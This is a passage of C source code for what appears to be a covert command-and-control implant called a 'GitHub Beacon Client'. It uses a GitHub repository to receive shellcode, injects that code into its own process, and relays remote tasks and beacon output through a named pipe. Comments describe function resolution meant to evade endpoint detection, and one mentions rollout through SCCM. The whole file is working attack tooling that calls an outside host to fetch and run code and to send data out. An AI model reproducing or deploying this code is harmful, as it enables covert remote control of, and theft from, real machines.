        (pPeekNamedPipe)GetProcAddressSafe(hKernel32, "PeekNamedPipe");
    pReadFile ReadFile = 
        (pReadFile)GetProcAddressSafe(hKernel32, "ReadFile");
    
    if (!SetNamedPipeHandleState || !PeekNamedPipe || !ReadFile) {
        return -1;
    }
    
    DWORD bytes_read;
    DWORD bytes_avail;
    DWORD frame_length;
    unsigned char length_bytes[4];
    unsigned char *data = NULL;
    
    // Set pipe to non-blocking mode
    DWORD mode = PIPE_READMODE_MESSAGE | PIPE_NOWAIT;
    SetNamedPipeHandleState(handle, &mode, NULL, NULL);
    
    // Peek to check if data is available
    if (!PeekNamedPipe(handle, NULL, 0, NULL, &bytes_avail, NULL)) {
        DWORD err = GetLastError();
        if (err == ERROR_NO_DATA || err == ERROR_PIPE_NOT_CONNECTED) {
            return 0; // No data available
        }
    }
    
    if (bytes_avail == 0) {
        return 0; // No data
    }
    
    // Read 4-byte length prefix
    if (!ReadFile(handle, length_bytes, 4, &bytes_read, NULL)) {
        DWORD err = GetLastError();
        if (err == ERROR_NO_DATA || err == ERROR_PIPE_NOT_CONNECTED) {
            return 0;
        }
        return -1; // Error
    }
    
    if (bytes_read != 4) {
        return -1;
    }
    
    // Unpack little-endian 32-bit unsigned int
    frame_length = length_bytes[0] | (length_bytes[1] << 8) | 
                   (length_bytes[2] << 16) | (length_bytes[3] << 24);
    
    // Debug: Show frame length from pipe
    printf("[DEBUG] Pipe frame length prefix: %u bytes (hex: %02x %02x %02x %02x)\n", 
           frame_length, length_bytes[0], length_bytes[1], length_bytes[2], length_bytes[3]);
    fflush(stdout);
    
    if (frame_length == 0 || frame_length > MAX_FRAME_SIZE) {
        printf("[!] ERROR: Invalid frame length: %u (max: %d)\n", frame_length, MAX_FRAME_SIZE);
        fflush(stdout);
        return -1; // Invalid frame length
    }
    
    // Allocate buffer for frame data
    data = malloc(frame_length);
    if (!data) {
        printf("[!] ERROR: Failed to allocate %u bytes for frame data\n", frame_length);
        fflush(stdout);
        return -1;
    }
    
    // Read the actual data
    DWORD total_read = 0;
    while (total_read < frame_length) {
        if (!ReadFile(handle, data + total_read, frame_length - total_read, &bytes_read, NULL)) {
            DWORD err = GetLastError();
            if (err == ERROR_NO_DATA || err == ERROR_PIPE_NOT_CONNECTED) {
                printf("[!] ERROR: Pipe read incomplete: read %u of %u bytes\n", total_read, frame_length);
                fflush(stdout);
                free(data);
                return 0;
            }
            printf("[!] ERROR: Pipe read failed: error %u\n", err);
            fflush(stdout);
            free(data);
            return -1;
        }
        total_read += bytes_read;
    }
    
    // Verify we read exactly the expected amount
    if (total_read != frame_length) {
        printf("[!] ERROR: Frame length mismatch: expected %u, read %u\n", frame_length, total_read);
        fflush(stdout);
        free(data);
        return -1;
    }
    
    printf("[DEBUG] Successfully read frame: %u bytes from pipe\n", frame_length);
    fflush(stdout);
    
    *data_out = data;
    *data_len_out = frame_length;
    return 1;
}

// Write frame to named pipe (EDR-safe)
static int write_frame_to_pipe(HANDLE handle, const unsigned char *data, int data_len) {
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) return 0;
    
    pWriteFile WriteFile = (pWriteFile)GetProcAddressSafe(hKernel32, "WriteFile");
    if (!WriteFile) return 0;
    
    DWORD bytes_written;
    DWORD length = data_len;
    unsigned char length_bytes[4];
    
    // Pack length as little-endian
    length_bytes[0] = length & 0xFF;
    length_bytes[1] = (length >> 8) & 0xFF;
    length_bytes[2] = (length >> 16) & 0xFF;
    length_bytes[3] = (length >> 24) & 0xFF;
    
    // Write length prefix
    if (!WriteFile(handle, length_bytes, 4, &bytes_written, NULL)) {
        return 0;
    }
    
    // Write data
    if (!WriteFile(handle, data, data_len, &bytes_written, NULL)) {
        return 0;
    }
    
    return 1;
}

// Signal handler for Ctrl+C
static BOOL WINAPI ConsoleHandler(DWORD dwType) {
    if (dwType == CTRL_C_EVENT) {
        printf("\n[*] Ctrl+C received, exiting gracefully...\n");
        g_running = 0;
        if (g_pipe_handle != INVALID_HANDLE_VALUE) {
            CloseHandle(g_pipe_handle);
            g_pipe_handle = INVALID_HANDLE_VALUE;
        }
        return TRUE;
    }
    return FALSE;
}

// Generate UUID for session name (auto-generated, no parameters needed)
static char* generate_session_uuid(void) {
    UUID uuid;
    RPC_STATUS status = UuidCreate(&uuid);
    
    if (status != RPC_S_OK && status != RPC_S_UUID_LOCAL_ONLY) {
        // Fallback: use timestamp-based name if UUID creation fails
        static char fallback_name[64];
        time_t now = time(NULL);
        snprintf(fallback_name, sizeof(fallback_name), "beacon_%ld", (long)now);
        return fallback_name;
    }
    
    // Format UUID as string: xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx
    static char uuid_str[37];
    snprintf(uuid_str, sizeof(uuid_str),
        "%08x-%04x-%04x-%02x%02x-%02x%02x%02x%02x%02x%02x",
        uuid.Data1, uuid.Data2, uuid.Data3,
        uuid.Data4[0], uuid.Data4[1], uuid.Data4[2], uuid.Data4[3],
        uuid.Data4[4], uuid.Data4[5], uuid.Data4[6], uuid.Data4[7]);
    
    return uuid_str;
}

int main(int argc, char *argv[]) {
    // Immediate output to verify we're running
    fflush(stdout);
    printf("DEBUG: Main function started\n");
    fflush(stdout);
    
    // Auto-generate UUID for session name (no parameters needed for SCCM deployment)
    printf("DEBUG: Generating UUID...\n");
    fflush(stdout);
    char *session_name = generate_session_uuid();
    
    printf("[*] Starting GitHub Beacon Client (auto-generated session: %s)\n", session_name);
    fflush(stdout);
    
    // Initialize EDR-safe function pointers
    printf("DEBUG: Initializing EDR-safe functions...\n");
    fflush(stdout);
    init_edr_safe_functions();
    
    // Initialize libcurl
    printf("DEBUG: Initializing libcurl...\n");
    fflush(stdout);
    CURLcode curl_init_result = curl_global_init(CURL_GLOBAL_DEFAULT);
    if (curl_init_result != CURLE_OK) {
        printf("[-] FAILED to initialize libcurl: %d\n", curl_init_result);
        fflush(stdout);
        return 1;
    }
    printf("DEBUG: libcurl initialized successfully\n");
    fflush(stdout);
    
    // Set up Ctrl+C handler
    SetConsoleCtrlHandler(ConsoleHandler, TRUE);
    
    // Step 1: Write initial "go" signal
    printf("[*] Writing initial beacon data to GitHub...\n");
    fflush(stdout);
    const unsigned char go_signal[] = {'g', 'o'};  // Explicit 2-byte array
    printf("DEBUG: Writing 'go' signal: %02x %02x (%d bytes)\n", go_signal[0], go_signal[1], 2);
    fflush(stdout);
    int write_result = github_write(session_name, go_signal, 2, 1, NULL);
    printf("DEBUG: github_write returned: %d\n", write_result);
    fflush(stdout);
    if (write_result == -1) {
        // Rate limited - wait and retry with exponential backoff
        printf("[!] Rate limited on initial write. Waiting 60 seconds...\n");
        fflush(stdout);
        SleepSafe(60000);
        write_result = github_write(session_name, (unsigned char*)"go", 2, 1, NULL);
        printf("DEBUG: Retry github_write returned: %d\n", write_result);
        fflush(stdout);
    }
    if (!write_result) {
        printf("[-] FAILED to write to GitHub! Check GitHub PAT and repo access\n");
        printf("DEBUG: Exiting due to GitHub write failure\n");
        fflush(stdout);
        curl_global_cleanup();
        return 1;
    }
    printf("[+] Successfully wrote initial beacon data to GitHub\n");
    fflush(stdout);
    
    // Step 2: Wait for stager from GitHub
    printf("[*] Waiting for stager/shellcode from GitHub...\n");
    unsigned char *stager = NULL;
    int stager_len = 0;
    char *stager_sha = NULL;
    
    while (!stager && g_running) {
        SleepSafe(3000);
        if (github_read(session_name, &stager, &stager_len, &stager_sha, 0)) {
            if (stager && stager_len > 0) {
                printf("[+] Received %d bytes stager from GitHub\n", stager_len);
                if (stager_sha) {
                    github_delete(session_name, stager_sha, 0);
                    free(stager_sha);
                    stager_sha = NULL;
                }
                break;
            }
            if (stager) {
                free(stager);
                stager = NULL;
            }
        }
    }
    
    if (!stager || !g_running) {
        printf("[-] Failed to receive stager\n");
        curl_global_cleanup();
        return 1;
    }
    
    // Step 3: Inject stager
    printf("[*] Injecting %d bytes into current process...\n", stager_len);
    if (!inject_stager(stager, stager_len)) {
        printf("[-] Injection failed\n");
        free(stager);
        curl_global_cleanup();
        return 1;
    }
    free(stager);
    
    printf("[+] Beacon injected successfully!\n");
    
    // Give beacon time to initialize
    printf("[*] Waiting 3 seconds for beacon to initialize...\n");
    SleepSafe(3000);
    
    // Step 4: Connect to named pipe (EDR-safe: dynamic resolution)
    printf("[*] Connecting to beacon named pipe...\n");
    printf("[*] Waiting for beacon to create named pipe: %s\n", PIPE_NAME);
    
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    typedef HANDLE (WINAPI *pCreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
    pCreateFileA CreateFileA_dyn = (pCreateFileA)GetProcAddressSafe(hKernel32, "CreateFileA");
    
    if (!CreateFileA_dyn) {
        printf("[-] Failed to resolve CreateFileA\n");
        curl_global_cleanup();
        return 1;
    }
    
    int attempts = 0;
    while (g_running) {
        g_pipe_handle = CreateFileA_dyn(
            PIPE_NAME,
            GENERIC_READ | GENERIC_WRITE,
            0, NULL, OPEN_EXISTING, 0, NULL
        );
        
        if (g_pipe_handle != INVALID_HANDLE_VALUE) {
            break;
        }
        
        attempts++;
        if (attempts % 10 == 0) {
            printf("[*] Still waiting for pipe... (attempt %d)\n", attempts);
        }
        SleepSafe(2000);
    }
    
    if (!g_running || g_pipe_handle == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to connect to pipe\n");
        curl_global_cleanup();
        return 1;
    }
    
    printf("[+] Connected to beacon pipe: %s\n", PIPE_NAME);
    printf("[*] Starting beacon relay loop (Ctrl+C to exit)\n");
    
    // Main relay loop
    time_t last_pipe_read = time(NULL);
    int poll_count = 0;
    
    while (g_running) {
        poll_count++;
        
        // Read from pipe (beacon output)
        unsigned char *pipe_data = NULL;
        int pipe_data_len = 0;
        int pipe_result = read_frame_from_pipe(g_pipe_handle, &pipe_data, &pipe_data_len);
        
        if (pipe_result == 1 && pipe_data && pipe_data_len > 0) {
            // For check-in data (>2 bytes), get current file SHA to replace "go" file
            // Without SHA, GitHub API might create duplicate or fail to update
            char *current_sha = NULL;
            if (pipe_data_len > 2) {
                // This is check-in data - get current file SHA to replace it
                unsigned char *dummy = NULL;
                int dummy_len = 0;
                if (github_read(session_name, &dummy, &dummy_len, &current_sha, 1)) {
                    if (dummy) free(dummy);
                    if (current_sha) {
                        printf("[DEBUG] Got current file SHA for update: %.8s...\n", current_sha);
                        fflush(stdout);
                    }
                }
            }
            time_t now = time(NULL);
            int time_since = (int)(now - last_pipe_read);
            printf("[+] Pipe read: %d bytes (check-in after %ds)\n", pipe_data_len, time_since);
            
            // read_frame_from_pipe strips the 4-byte length prefix
            // pipe_data contains only raw beacon output (no length prefix)
            
            // Validate check-in size - first check-in should be ~132 bytes
            if (pipe_data_len > 150 && time_since < 10) {
                printf("[!] WARNING: First check-in is %d bytes (expected ~132 bytes)\n", pipe_data_len);
                printf("[!] This might indicate multiple frames were combined or frame corruption\n");
                printf("[!] Hex dump of first 16 bytes: ");
                int dump_len = pipe_data_len < 16 ? pipe_data_len : 16;
                for (int i = 0; i < dump_len; i++) {
                    printf("%02x ", pipe_data[i]);
                }
                printf("\n");
                fflush(stdout);
            }
            
            // Verify data length matches expected check-in size (typically 128-132 bytes for first check-in)
            // If it's much larger, something might be wrong
            if (pipe_data_len > 500) {
                printf("[!] WARNING: Unexpected large check-in size: %d bytes (expected ~132 bytes)\n", pipe_data_len);
                printf("[!] This might indicate the length prefix was included or data corruption\n");
            }
            
            // Check if we're still in rate limit backoff period
            if (g_rate_limit_until > 0 && now < g_rate_limit_until) {
                int remaining = (int)(g_rate_limit_until - now);
                printf("[!] Still in rate limit backoff (%d seconds remaining). Skipping write.\n", remaining);
                free(pipe_data);
                SleepSafe(5000);  // Sleep 5 seconds before next check
                continue;
            }
            
            // Debug: Show first few bytes of data being written
            printf("[DEBUG] Writing %d bytes to GitHub. First 8 bytes (hex): ", pipe_data_len);
            int preview_len = pipe_data_len < 8 ? pipe_data_len : 8;
            for (int i = 0; i < preview_len; i++) {
                printf("%02x ", pipe_data[i]);
            }
            printf("\n");
            fflush(stdout);
            
            // Calculate expected Base64 length for verification
            int expected_b64_len = ((pipe_data_len + 2) / 3) * 4;
            printf("[DEBUG] Expected Base64 length: %d bytes (input: %d bytes)\n", expected_b64_len, pipe_data_len);
            fflush(stdout);
            
            // Pass current_sha to ensure we UPDATE the file correctly (replace, not append)
            int write_result = github_write(session_name, pipe_data, pipe_data_len, 1, current_sha);
            if (write_result == -1) {
                // Rate limited - set backoff (exponential: 60s, 120s, 240s, max 3600s)
                if (g_rate_limit_backoff == 0) {
                    g_rate_limit_backoff = 60;
                } else if (g_rate_limit_backoff < 3600) {
                    g_rate_limit_backoff *= 2;
                }
                g_rate_limit_until = now + g_rate_limit_backoff;
                printf("[!] Rate limited. Backing off for %d seconds (until %ld)\n", 
                       g_rate_limit_backoff, (long)g_rate_limit_until);
                free(pipe_data);
                SleepSafe(5000);  // Sleep 5 seconds before next check
                continue;
            } else if (write_result) {
                // Success - reset backoff
                g_rate_limit_backoff = 0;
                g_rate_limit_until = 0;
                printf("[+] Wrote %d bytes to GitHub (beacon check-in)\n", pipe_data_len);
            } else {
                printf("[!] Failed to write to GitHub (non-rate-limit error)\n");
            }
            
            last_pipe_read = now;
            if (current_sha) free(current_sha);
            free(pipe_data);
        } else if (pipe_result == -1) {
            printf("[-] Pipe read error\n");
        }
        
        // Read from GitHub (commands for beacon)
        unsigned char *task_data = NULL;
        int task_data_len = 0;
        char *task_sha = NULL;
        
        // Debug: Log that we're checking for tasks
        static int task_check_count = 0;
        task_check_count++;
        if (task_check_count % 10 == 0) {
            printf("[DEBUG] Checking for tasks from GitHub (check #%d)\n", task_check_count);
            fflush(stdout);
        }
        
        if (github_read(session_name, &task_data, &task_data_len, &task_sha, 0)) {
            if (task_data && task_data_len > 0) {
                if (task_data_len == 1) {
                    printf("[+] Empty task from GitHub (1 byte) - relaying to keep session alive\n");
                } else {
                    printf("[+] Task from GitHub: %d bytes (SHA: %s)\n", task_data_len, task_sha ? task_sha : "unknown");
                    
                    // Validate task size - commands are typically 8-64 bytes
                    // Tasks >64 bytes are likely corrupted or stale data
                    if (task_data_len < 8 || task_data_len > 64) {
                        printf("[!] Invalid task size: %d bytes (expected 8-64 bytes for commands)\n", task_data_len);
                        printf("[!] Skipping task - likely corrupted or stale data from GitHub\n");
                        if (task_sha) {
                            github_delete(session_name, task_sha, 0);
                            free(task_sha);
                        }
                        free(task_data);
                        continue;  // Skip this task
                    }
                    
                    // Debug: Show first 16 bytes of task (more for verification)
                    printf("[DEBUG] Task first 16 bytes (hex): ");
                    int preview_len = task_data_len < 16 ? task_data_len : 16;
                    for (int i = 0; i < preview_len; i++) {
                        printf("%02x ", task_data[i]);
                    }
                    printf("\n");
                    
                    // Debug: Show expected Base64 length for this task size
                    int expected_b64 = ((task_data_len + 2) / 3) * 4;
                    printf("[DEBUG] Expected Base64 length for %d bytes: %d chars\n", task_data_len, expected_b64);
                    fflush(stdout);
                }
                
                // Write task to pipe with frame format (4-byte length prefix + data)
                if (write_frame_to_pipe(g_pipe_handle, task_data, task_data_len)) {
                    if (task_data_len > 1) {
                        printf("[+] Wrote %d bytes to beacon pipe (frame: 4-byte length + %d bytes data)\n", 
                               task_data_len + 4, task_data_len);
                        fflush(stdout);
                    }
                } else {
                    printf("[-] Failed to write to pipe (WriteFile error)\n");
                    fflush(stdout);
                }
                
                if (task_sha) {
                    printf("[DEBUG] Deleting task file (SHA: %s)\n", task_sha);
                    fflush(stdout);
                    github_delete(session_name, task_sha, 0);
                    free(task_sha);
                }
                
                free(task_data);
            } else {
                printf("[DEBUG] github_read returned success but no data (file might be empty or deleted)\n");
                fflush(stdout);
            }
        } else {
            // Debug: Log when github_read fails (file doesn't exist, network error, etc.)
            static int read_fail_count = 0;
            read_fail_count++;
            if (read_fail_count % 20 == 0) {
                printf("[DEBUG] github_read failed (no task file or network error, check #%d)\n", read_fail_count);
                fflush(stdout);
            }
        }
        
        // Heartbeat logging
        time_t now = time(NULL);
        if (now - last_pipe_read > 60) {
            printf("[*] No pipe activity for %ds (beacon may be sleeping per profile)\n",
                   (int)(now - last_pipe_read));
            last_pipe_read = now;
        }
        
        // Print dot every 10 polls
        if (poll_count % 10 == 0) {
            printf(".");
            fflush(stdout);
        }
        
        SleepSafe(1000); // 1 second sleep (matches Python beacon, 3,600 polls/hour - safe with 5,000/hour limit)
    }
    
    printf("\n[*] Exiting...\n");
    
    if (g_pipe_handle != INVALID_HANDLE_VALUE) {
        CloseHandleSafe(g_pipe_handle);
    }
    
    curl_global_cleanup();
    return 0;
}

